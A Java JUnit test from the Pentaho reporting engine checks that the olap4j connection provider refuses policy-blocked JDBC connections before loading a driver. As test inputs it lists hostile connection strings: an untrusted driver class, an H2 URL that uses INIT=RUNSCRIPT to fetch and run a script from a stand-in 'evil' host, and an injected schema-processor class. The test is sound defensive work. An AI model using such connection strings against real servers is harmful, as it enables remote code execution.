/*! ******************************************************************************
 *
 * Pentaho
 *
 * Copyright (C) 2026 by Pentaho Canada Inc. : http://www.pentaho.com
 *
 * Use of this software is governed by the Business Source License included
 * in the LICENSE.TXT file.
 *
 * Change Date: 2030-06-15
 ******************************************************************************/

package org.pentaho.reporting.engine.classic.extensions.datasources.olap4j.connections;

import org.junit.Test;

import java.sql.SQLException;

import static org.junit.Assert.assertTrue;
import static org.junit.Assert.fail;

/** CWBA-298: the olap4j provider refuses connections the JDBC policy refuses, before loading the driver. */
public class DriverConnectionProviderPolicyTest {
  /** The test configuration turns the policy off for the other suites (embedded test databases); on here. */
  @org.junit.Before
  public void policyOn() {
    org.pentaho.reporting.engine.classic.core.ClassicEngineBoot.getInstance().start();
    org.pentaho.reporting.engine.classic.core.ClassicEngineBoot.getInstance().getEditableConfig()
      .setConfigProperty( org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.JdbcPolicies.MODE, "ALLOW_LIST" );
  }

  @org.junit.After
  public void policyAsConfigured() {
    org.pentaho.reporting.engine.classic.core.ClassicEngineBoot.getInstance().getEditableConfig()
      .setConfigProperty( org.pentaho.reporting.engine.classic.core.modules.misc.datafactory.sql.JdbcPolicies.MODE, "OFF" );
  }

  @Test
  public void refusedBeforeTheDriverLoads() {
    String[][] refused = { { "com.example.Evil", "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x" },
      { null, "jdbc:mondrian:Jdbc='jdbc:h2:mem:x;INIT=RUNSCRIPT FROM ''http://evil''';Catalog=x" },
      { null, "jdbc:mondrian:Jdbc=jdbc:postgresql://db/x;DynamicSchemaProcessor=com.evil.P" } };
    for ( String[] r : refused ) {
      DriverConnectionProvider d = new DriverConnectionProvider();
      d.setDriver( r[ 0 ] );
      d.setUrl( r[ 1 ] );
      try {
        d.createConnection( null, null );
        fail( r[ 1 ] );
      } catch ( SQLException e ) {
        assertTrue( e.getMessage(), e.getMessage().contains( "isn't allowed on this server" ) );
      }
    }
  }
}
